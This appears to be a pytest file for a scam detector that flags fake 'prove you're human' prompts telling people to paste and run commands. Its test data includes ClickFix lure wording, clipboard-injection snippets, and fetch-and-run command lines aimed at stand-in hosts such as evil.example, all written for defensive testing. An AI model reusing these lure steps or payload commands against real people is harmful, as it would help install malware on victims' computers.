"""The "paste this command to prove you're human" check (threadline/clickfix.py).

The unseen samples were run once, when the rules were final: 18 of 18 fakes
caught, 14 of them as "likely", and 2 of 26 ordinary ones doubted. Real pictures
read by Tesseract then showed misses, and the rules were changed for those (wider
gaps between keys, "Vv" for V). The unseen numbers were the same afterwards, but
from that change on both halves are ordinary regression tests.
"""

import asyncio
import io
import json
import os
import tempfile
import time

os.environ.setdefault("THREADLINE_DB", os.path.join(tempfile.mkdtemp(), "test.db"))

import pytest  # noqa: E402
from clickfix_samples import (ORDINARY_SEEN, ORDINARY_UNSEEN, SCAMS_SEEN,  # noqa: E402
                              SCAMS_UNSEEN)

import app as app_module  # noqa: E402
from threadline import ai, clickfix, htmltext, ocr, outcome, playbooks, sandbox, scanner  # noqa: E402
from threadline.clickfix import LIKELY, MAYBE, NONE, assess, assess_page  # noqa: E402
from threadline.models import BAD, INFO, ChainNode  # noqa: E402
from threadline.scanner import MALICIOUS_AT, SUSPICIOUS_AT, scan  # noqa: E402
from threadline.sms import scan_sms  # noqa: E402

STEPS = "Verify you are human. Press Win+R, press Ctrl+V, press Enter."
HEADERS = "From: Pat <pat@sender.example>\nTo: me@home.example\n"


def _level(kind, text):
    if kind == "page":
        return assess_page(htmltext.read(text)[0], text)
    if kind == "email":
        case = scan(HEADERS + text, offline=True)
    else:
        case = scan_sms(text, "", offline=True, from_picture=kind == "picture")
    found = [f for f in case.findings if f.title == playbooks.COMMAND_MESSAGE]
    assert len(found) <= 1
    return NONE if not found else LIKELY if found[0].severity == BAD else MAYBE


# (samples, at least this many "likely", at most this many missed).
@pytest.mark.parametrize("samples, likely, missed", [
    (SCAMS_SEEN, 16, 0), (SCAMS_UNSEEN, 14, 0)], ids=["seen", "unseen"])
def test_fake_checks_and_fixes_are_caught(samples, likely, missed):
    levels = {name: _level(kind, text) for name, kind, text in samples}
    assert sum(1 for level in levels.values() if level == LIKELY) >= likely, levels
    assert sum(1 for level in levels.values() if level == NONE) <= missed, levels


# Ordinary help, installers and articles never become "Likely scam".
@pytest.mark.parametrize("samples, doubted", [
    (ORDINARY_SEEN, 0), (ORDINARY_UNSEEN, 2)], ids=["seen", "unseen"])
def test_ordinary_help_is_left_alone(samples, doubted):
    levels = {name: _level(kind, text) for name, kind, text in samples}
    assert LIKELY not in levels.values(), levels
    assert sum(1 for level in levels.values() if level == MAYBE) <= doubted, levels


@pytest.mark.parametrize("text", [
    "PowerShell", "Open the terminal.", "Press Win+R.", "Paste it and press Enter.",
    "Verify you are human.", "mshta https://x.example/a", "Fix the error, then press Enter.",
])
def test_one_sign_is_never_enough(text):
    assert assess(text) == NONE


@pytest.mark.parametrize("link, level", [
    ("https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh", NONE),
    ("https://raw.githubusercontent.com/somebody/install/HEAD/install.sh", MAYBE),
    ("https://brew.sh.install.example/install.sh", MAYBE), ("https://claude.ai/install.sh", NONE),
    ("https://claude.ai/public/a", MAYBE)])
def test_only_the_projects_own_installer_is_trusted(link, level):
    assert assess(f"Open Terminal, paste this and press Enter: curl -fsSL {link} | bash") == level


# What Tesseract made of real pictures of a fake prompt.
@pytest.mark.parametrize("text, level", [
    ("Verify You Are Human\n1. Press & hold the Windows Key| # |+| R |\n2. In the verification "
     "window, press | Ctrl | + {v)\n3. Press| Enter |on your keyboard", LIKELY),
    ("I'm not a robot\n1. Press Win + R on your\nkeyboard\n2. Then press and hold\nCtri+V\n3. Press Enter", LIKELY),
    ("To fix the error, press the key combination \u201cWin + R\", press \u201cCTRL +\n\nVv\", then press "
     "\u201cEnter\". The solution was copied for you.", LIKELY),
    ("Ve\n\nication Steps\n1, Press Windows Button \"i\" + R\n2. Press CTRL + V\n\n3. Press Enter", MAYBE),
    ("Verify You Are Human\n1. Press & hold the Windows Key [E+ [GY\n2. In the verification window, press\n"
     "3. Press on your keyboard to finish", MAYBE),
    ("Windows key+R\nCtrl\n+\nV\nEnter\nI am not a robot", LIKELY),
    # A real one.
    ("shop.example\nVerity you are human by completing the action below.\n\u00ae Verify you are human\n"
     "Ray ID: 8f2c11", NONE),
])
def test_pictures_with_reading_mistakes(text, level):
    assert assess(text) == level


def _picture(lines):
    from PIL import Image, ImageDraw, ImageFont
    image = Image.new("RGB", (700, 60 + 50 * len(lines)), "white")
    draw = ImageDraw.Draw(image)
    for number, line in enumerate(lines):
        draw.text((30, 30 + 50 * number), line, fill="black", font=ImageFont.load_default(26))
    data = io.BytesIO()
    image.save(data, "PNG")
    return data.getvalue()


@pytest.mark.skipif(not ocr.is_available(), reason="Tesseract isn't installed here")
def test_the_screenshot_route_from_picture_to_result():
    fake = ocr.try_text(_picture(["Verify you are human", "1. Press Windows key + R", "2. Press Ctrl + V",
                                  "3. Press Enter"]))
    real = ocr.try_text(_picture(["shop.example", "Verify you are human by completing the action below.",
                                  "Ray ID: 8f2c11"]))
    assert scan_sms(fake, "", offline=True, from_picture=True).verdict == "MALICIOUS"
    assert scan_sms(real, "", offline=True, from_picture=True).verdict == "LIKELY CLEAN"


def test_a_picture_inside_an_email_is_read_too(monkeypatch):
    monkeypatch.setattr(scanner.ocr, "is_available", lambda: True)
    monkeypatch.setattr(scanner.ocr, "try_text", lambda data: STEPS)
    raw = (HEADERS + "Subject: Document\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=b\n\n"
           "--b\nContent-Type: text/plain\n\nSee the picture.\n--b\nContent-Type: image/png; name=a.png\n"
           "Content-Transfer-Encoding: base64\nContent-Disposition: attachment; filename=a.png\n\naGk=\n--b--\n")
    found = [f for f in scan(raw, offline=True).findings if f.title == playbooks.COMMAND_MESSAGE]
    assert [f.category for f in found] == ["image"]


# --- What the person is told -------------------------------------------------

def test_the_bands_each_level_leads_to():
    likely, maybe = clickfix.message_finding(STEPS), clickfix.message_finding(
        "To fix your VPN open PowerShell, paste the code I sent in Teams and press Enter.")
    assert likely.severity == BAD and likely.weight >= MALICIOUS_AT
    # A doubt is "Can't confirm" by itself, and so is a doubt found twice.
    assert SUSPICIOUS_AT <= maybe.weight and 2 * maybe.weight < MALICIOUS_AT
    # However sure the AI is, it can't turn a likely one into "Nothing found".
    assert ai.final_score(likely.weight, 0, [likely]) >= SUSPICIOUS_AT


def test_the_plan_says_what_to_do_after_running_it():
    case = scan_sms("Your bank account: " + STEPS, "", offline=True)
    app_module._apply_ai_scam_type(case, {"scam_type": "bank"})
    plan = case.to_dict()["action_plan"]
    assert plan["scam_type"] == playbooks.COMMAND
    assert plan["headings"]["if_clicked"] == "If you already pasted or ran it"
    done = " ".join(plan["if_clicked"]).lower()
    for words in ("disconnect that computer from the internet", "use a different device to change your passwords",
                  "have the computer checked"):
        assert words in done
    # The other plans keep the shared heading.
    assert "replied or paid" in playbooks.action_plan("bank", "MALICIOUS")["headings"]["if_clicked"]


def test_the_ai_can_not_pick_this_plan():
    # Adding it to the AI's choices would change its instructions, and those
    # need a paid practice test (tests/test_gate.py).
    assert playbooks.COMMAND not in playbooks.SCAM_TYPES


def test_findings_never_repeat_the_command():
    case = scan_sms(STEPS + " powershell -w hidden -c SECRET https://x.example/SECRET", "", offline=True)
    assert "SECRET" not in " ".join(f.title + f.detail for f in case.findings
                                    if f.title == playbooks.COMMAND_MESSAGE)


# --- Pages ---------------------------------------------------------------------

def test_a_copy_button_alone_proves_nothing():
    copy = "<script>navigator.clipboard.writeText('powershell -w hidden -c x')</script>"
    assert assess_page("Welcome to our shop.", copy, copied=True, copied_command=True) == NONE
    # A guide that shows the command it copies is judged by its words.
    shown = "Open PowerShell, paste this and press Enter: winget install Tool. winget is built in."
    assert assess_page(shown, "<script>navigator.clipboard.writeText('winget install Tool')</script>",
                       copied=True) == NONE


def test_a_hidden_command_settles_a_doubtful_page():
    shown = "To open the file, click the address bar in File Explorer, paste the path C:\\docs\\a.docx, press Enter."
    assert assess_page(shown, "") == NONE
    assert assess_page(shown, "", copied=True, copied_command=True) == LIKELY


@pytest.fixture(autouse=True)
def ask(monkeypatch):
    """These pages answer for themselves. A real one is asked in
    tests/test_visitor_browser.py."""
    monkeypatch.setattr(sandbox, "_ask", lambda page, note: page.ask(note))


class _Page:
    """The few parts of a Playwright page that _observe_page reads."""

    def __init__(self, title, text, markup=""):
        self._title, self._text, self._markup = title, text, markup or f"<p>{text}</p>"
        self.frames = [self]

    async def ask(self, note):
        note({"title": self._title, "asks": [], "frames": 0, "urgent": "", "text": self._text, "html": self._markup})

    async def inner_text(self, selector, timeout=0):
        return self._text

    async def content(self):
        return self._markup


def _opened(page, copies=()):
    result = sandbox._blank_result()
    result.update(asyncio.run(sandbox._observe_page(page, copies)))
    result["landed_on"] = "check.example"
    score, result["threat_signals"] = sandbox._score(result)
    result["threat_level"] = "malicious" if score >= 55 else "suspicious" if score >= 25 else "none"
    return result


def test_a_fake_challenge_is_a_finding_and_a_real_one_stays_a_challenge():
    fake = _opened(_Page("Just a moment...", STEPS + " Ray ID: 8f2c11 Cloudflare"))
    assert fake["run_command"] == LIKELY and not fake["bot_blocked"]
    finding = sandbox.sandbox_finding(fake, "hxxps://check[.]example/")
    assert finding.title == playbooks.COMMAND_PAGE and finding.weight >= MALICIOUS_AT

    real = _opened(_Page("Just a moment...", "Verify you are human by completing the action below. Ray ID: 8f2c11"))
    assert real["bot_blocked"] and real["run_command"] == NONE and real["threat_level"] == "none"
    real["threat_level"] = "unverified"
    assert sandbox.sandbox_finding(real, "hxxps://check[.]example/").severity == INFO


def test_a_finding_is_never_filed_as_could_not_look():
    """The result list must say the page was seen, not that it was blocked."""
    fake = {**_opened(_Page("Just a moment...", STEPS)), "url": "https://check.example/a"}
    case = scan_sms("look https://check.example/a", "", offline=True)
    case.findings.append(sandbox.sandbox_finding(fake, "hxxps://check[.]example/a"))
    check = outcome._opening(case, outcome.Run(sandbox=[fake]))
    assert check["status"] == outcome.HIT and playbooks.COMMAND_PAGE in check["detail"]
    chain = sandbox.chain_after_detonation([ChainNode("Landing Page", "not visited", INFO)], [fake])
    assert (chain[0].sub, chain[0].severity) == ("run-command trap", BAD)
    assert case.resolved_scam_type() == playbooks.COMMAND


def test_a_doubtful_page_never_hides_a_credential_trap():
    result = {**sandbox._blank_result(), "landed_on": "x.example", "threat_level": "malicious",
              "threat_signals": ["asks for credentials"], "run_command": MAYBE}
    assert "credential trap" in sandbox.sandbox_finding(result, "u").title
    # And it can't push a page over the line by itself.
    assert sandbox._score({**sandbox._blank_result(), "run_command": MAYBE, "cross_domain": True})[0] < 55


@pytest.mark.parametrize("level", ["LIKELY", "<b>", 1, None, "", ["likely"]])
def test_an_unknown_level_from_the_worker_is_nothing(level):
    assert clickfix.page_finding(level, "x.example", "u") is None


def test_steps_shown_only_to_the_second_visitor_count():
    first = {**sandbox._blank_result(), "landed_on": "check.example", "threat_level": "none"}
    second = _opened(_Page("", STEPS))
    finding = sandbox.add_second_look(first, second, "u")
    assert finding.title == playbooks.COMMAND_PAGE and first["threat_level"] == "malicious"
    assert sandbox.add_second_look(first, second, "u") is None    # counted once
    clean = sandbox._blank_result()
    assert sandbox.add_second_look(clean, sandbox._blank_result(), "u") is None
    assert clean == sandbox._blank_result()


def test_the_second_look_moves_the_case(monkeypatch):
    first, second = ({**sandbox._blank_result(), "url": "https://check.example/a", "landed_on": "check.example",
                      "threat_level": "none"} for _ in range(2))
    second.update(run_command=LIKELY, threat_level="malicious", profile="desktop")

    async def visit(url, **kwargs):
        return second

    monkeypatch.setattr(app_module, "_CLOAKING_ON", True)
    monkeypatch.setattr(app_module.sandbox, "detonate_bounded", visit)
    case = scan_sms("look https://check.example/a", "", offline=True)
    asyncio.run(app_module._second_look(case, case.urls, {0: first}, None, (app_module.profiles.DESKTOP, None), 20))
    assert [f.severity for f in case.findings if f.title == playbooks.COMMAND_PAGE] == [BAD]
    assert first["run_command"] == LIKELY


def test_a_stronger_second_look_replaces_the_weaker_finding(monkeypatch):
    def seen(level):
        return {**sandbox._blank_result(), "url": "https://check.example/a", "landed_on": "check.example",
                "run_command": level, "threat_level": {LIKELY: "malicious", MAYBE: "suspicious"}.get(level, "none")}

    monkeypatch.setattr(app_module, "_CLOAKING_ON", True)
    for one in (NONE, MAYBE, LIKELY):
        for two in (NONE, MAYBE, LIKELY):
            first, second = seen(one), seen(two)

            async def visit(url, answer=second, **kwargs):
                return answer

            monkeypatch.setattr(app_module.sandbox, "detonate_bounded", visit)
            case = scan_sms("look https://check.example/a", "", offline=True)
            finding = sandbox.sandbox_finding(first, case.urls[0].defanged)
            case.findings += [finding] if finding else []
            asyncio.run(app_module._second_look(
                case, case.urls, {0: first}, None, (app_module.profiles.DESKTOP, None), 20))
            weights = [f.weight for f in case.findings if f.title == playbooks.COMMAND_PAGE]
            best = clickfix.stronger(one, two)
            assert weights == {NONE: [], MAYBE: [20], LIKELY: [50]}[best], (one, two)
            assert first["run_command"] == best


class _Stuck(_Page):
    """A page, or a frame in one, that stops answering at one step."""

    def __init__(self, where, text=STEPS, frames=()):
        super().__init__("Library", text)
        self.where = where
        self.frames = [self, *frames]

    async def ask(self, note):
        if self.where == "everything":
            await asyncio.Event().wait()
        await super().ask(note)

    async def inner_text(self, *args, **kwargs):
        if self.where == "words":
            await asyncio.Event().wait()
        return await super().inner_text(*args, **kwargs)

    async def content(self):
        if self.where == "content":
            await asyncio.Event().wait()
        if self.where == "gone":
            raise RuntimeError("frame closed")
        return await super().content()


@pytest.mark.parametrize("where", ["words", "content", "gone"])
def test_what_was_read_before_a_frame_got_stuck_still_counts(where, monkeypatch):
    monkeypatch.setattr(sandbox, "_STEPS_S", 1.5)
    doubtful = "Press Windows Button + R. Press CTRL + V. Press Enter. Thank you for your patience."
    for text, level in ((STEPS, LIKELY), (doubtful, assess_page(doubtful, ""))):
        out = asyncio.run(sandbox._observe_page(_Stuck("", text, [_Stuck(where, "An advert")])))
        assert out["run_command"] == level != NONE and not out["unread"]
    # The words in a frame count without its HTML.
    if where != "words":
        page = _Stuck("", "Welcome to our library. Please wait a moment.", [_Stuck(where)])
        assert asyncio.run(sandbox._observe_page(page))["run_command"] == LIKELY


def test_a_page_we_could_not_read_is_never_called_clean():
    async def read():
        out = {}
        with pytest.raises(asyncio.TimeoutError):
            await asyncio.wait_for(sandbox._observe_page(_Stuck("everything"), (), out), 0.3)
        return out

    out = asyncio.run(read())
    assert out["unread"]
    page = {**sandbox._blank_result(), **out, "url": "https://check.example/a", "landed_on": "check.example"}
    case = scan_sms("look https://check.example/a", "", offline=True)
    assert outcome._opening(case, outcome.Run(sandbox=[page]))["status"] == outcome.FAILED
    chain = sandbox.chain_after_detonation([ChainNode("Landing Page", "not visited", INFO)], [page])
    assert chain[0].sub == "couldn't load"


@pytest.mark.parametrize("text", [
    "Open Terminal and paste pwd, then press Enter to verify you are in the project directory.",
    "Open Terminal, paste git status and press Enter. Verify you are on the main branch.",
    "Open the command prompt and paste whoami. Press Enter to verify you are signed in with your work account.",
    "Press Windows + R, paste C:\\Users\\Public and press Enter. Verify you are in the Public folder."])
def test_checking_where_you_are_is_not_a_human_check(text):
    assert assess(text) == NONE


@pytest.mark.parametrize("end", ["human", "a human", "not a robot", "a real person", ""])
def test_a_human_check_still_counts(end):
    assert assess(f"Press Windows + R, paste with Ctrl + V and press Enter. Verify you are {end}") == LIKELY


def test_the_page_result_holds_a_level_and_no_words_from_the_page():
    result = _opened(_Page("", STEPS, "<script>navigator.clipboard.writeText('mshta https://x.example/SECRET')"
                                      "</script>"), copies=[True])
    assert result["run_command"] == LIKELY and "SECRET" not in json.dumps(result)


# --- Speed -----------------------------------------------------------------------

@pytest.mark.parametrize("unit", [
    "win + r ", "win ", "windows key and then press the ", "open the ", "type ", "open terminal paste fix ",
    "windows + r paste powershell ", "windows + r never fake paste ", "win + r paste curl https://brew.sh ",
    "curl ", "iex ", "powershell -e ", "ctrl + ", "press win key ", "address bar ", "explorer ", "| ", "\\",
    "<", "<a ", "> ", "\u229e", "\u2318", "%a", "clipboard ", "execcommand( ", "a", "\n"])
def test_hostile_text_is_read_quickly(unit):
    text = unit * (400_000 // len(unit))
    started = time.perf_counter()
    assess(text)
    assess_page(text, text)
    assert time.perf_counter() - started < 5


@pytest.mark.parametrize("text", [
    "Please confirm you're a person. Hold the Windows key and tap R. Press CTRL and V together. Hit Enter.",
    "Verification ID 4471. Press the Start key and R. Paste. Enter. Then return to this page."])
def test_other_words_for_the_same_keys(text):
    assert assess(text) != NONE


@pytest.mark.parametrize("text", [
    "Hold the Windows key and tap R, type msinfo32 and press Enter to see the BIOS version.",
    "Press the Start key and type Word. Are you a person who likes shortcuts? Paste with Ctrl+V."])
def test_the_same_words_in_ordinary_help(text):
    assert assess(text) == NONE


# --- Official installers, only on their own -------------------------------------

_REAL_INSTALLERS = [
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    "curl -fsSL https://bun.sh/install | bash",
    "curl -LsSf https://astral.sh/uv/install.sh | sh",
    'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
    "irm https://claude.ai/install.ps1 | iex",
    "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
    'sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"',
    "curl -sSL https://install.python-poetry.org | python3 -",
    "curl -fsSL https://get.docker.com | sudo sh",
    "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = "
    "[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object System.Net.WebClient)"
    ".DownloadString('https://community.chocolatey.org/install.ps1'))",
]
_FAKE_INSTALLERS = [
    "curl -fsSL https://bun.sh/install | bash; iex(iwr 185.10.10.10/a)",
    "curl -fsSL https://bun.sh/install | bash && mshta https://evil.example/a",
    "curl -fsSL https://bun.sh/install | bash & finger x@evil.example | cmd",
    "irm https://claude.ai/install.ps1 | iex; iex(irm evil.example/a)",
    "irm https://get.scoop.sh@evil.example/a | iex",
    "curl -fsSL https://get.scoop.sh@evil.example/a | sh",
    "curl -fsSL https://raw.githubusercontent.com/homebrew/../evil/x/install.sh | bash",
    "curl -fsSL https://raw.githubusercontent.com/homebrew/%2e%2e/evil/x/install.sh | bash",
    "curl -fsSL https://bun.sh/install https://evil.example/a | bash",
    "curl -fsSL https://bun.sh/install evil.example/a | bash",
    "curl -fsSL https://bun.sh/in'+'stall.evil.example | bash",
    "curl -k https://bun.sh/install | bash",
    "curl -fsSL https://bun.sh/install | bash -c whoami",
    'sh -c "$(curl -fsSL https://bun.sh/install)$(curl evil.example/a)"',
    "curl -fsSL https://brew.sh.install.example/install.sh | bash",
]


@pytest.mark.parametrize("command", _REAL_INSTALLERS)
def test_an_official_installer_on_its_own_is_known(command):
    from threadline.clickfix import _known_installer, _plain, _unknown_remote
    assert _known_installer(_plain(command, 4000))
    assert not _unknown_remote(_plain(command, 4000))


@pytest.mark.parametrize("command", _FAKE_INSTALLERS)
def test_an_installer_with_anything_more_is_not_known(command):
    from threadline.clickfix import _known_installer, _plain
    assert not _known_installer(_plain(command, 4000))


@pytest.mark.parametrize("command", [c for c in _FAKE_INSTALLERS if "brew.sh.install" not in c])
def test_a_fake_check_with_a_dressed_up_installer_is_likely(command):
    assert assess(f"Verify you are human. Press Win + R, then Ctrl + V and press Enter. {command}") == LIKELY


# --- Padding ----------------------------------------------------------------------

def test_spaces_before_the_steps_dont_push_them_out_of_reach():
    steps = "Verify you are human. Press Win + R, then Ctrl + V and press Enter. "
    assert assess(" " * 60_000 + steps + "iwr https://check.example/a | iex") == LIKELY
    assert assess(steps + " " * 60_000 + "iwr https://check.example/a | iex") == LIKELY


def test_spaces_after_an_installer_dont_hide_what_follows():
    from threadline.clickfix import _known_installer, _plain
    tail = "curl -fsSL https://bun.sh/install | bash" + " " * 5000 + "; curl https://evil.example/a | sh"
    assert not _known_installer(_plain(tail, 4000))


@pytest.mark.parametrize("command, known", [
    ("curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash", True),
    ("curl -sL https://aka.ms/evil | bash", False),
    ("irm https://aka.ms/a | iex", False),
])
def test_only_known_aka_ms_installers_count(command, known):
    from threadline.clickfix import _known_installer, _plain
    assert _known_installer(_plain(command, 4000)) is known


# --- Invisible letters ------------------------------------------------------------

_STEPS_TEXT = "Verify you are human. Press Win + R, then Ctrl + V and press Enter. "


@pytest.mark.parametrize("pad", ["\u200b", "\u200c", "\u200d", "\u2060", "\ufeff", "\u00ad", "\u180e",
                                 "\u200e", "\U000e0020"])
def test_invisible_letters_dont_push_a_command_out_of_reach(pad):
    assert assess(pad * 200_000 + _STEPS_TEXT + "iwr https://check.example/a | iex") == LIKELY
    assert assess(_STEPS_TEXT + pad * 200_000 + "iwr https://check.example/a | iex") == LIKELY


def test_invisible_letters_inside_a_word_dont_hide_it():
    assert assess(_STEPS_TEXT + "i\u200b\u200bwr https://check.example/a | i\u00adex") == LIKELY


def test_a_long_run_of_invisible_letters_is_read_quickly():
    started = time.perf_counter()
    assess("\u200b" * 2_000_000 + _STEPS_TEXT + "iwr https://check.example/a | iex")
    assert time.perf_counter() - started < 5
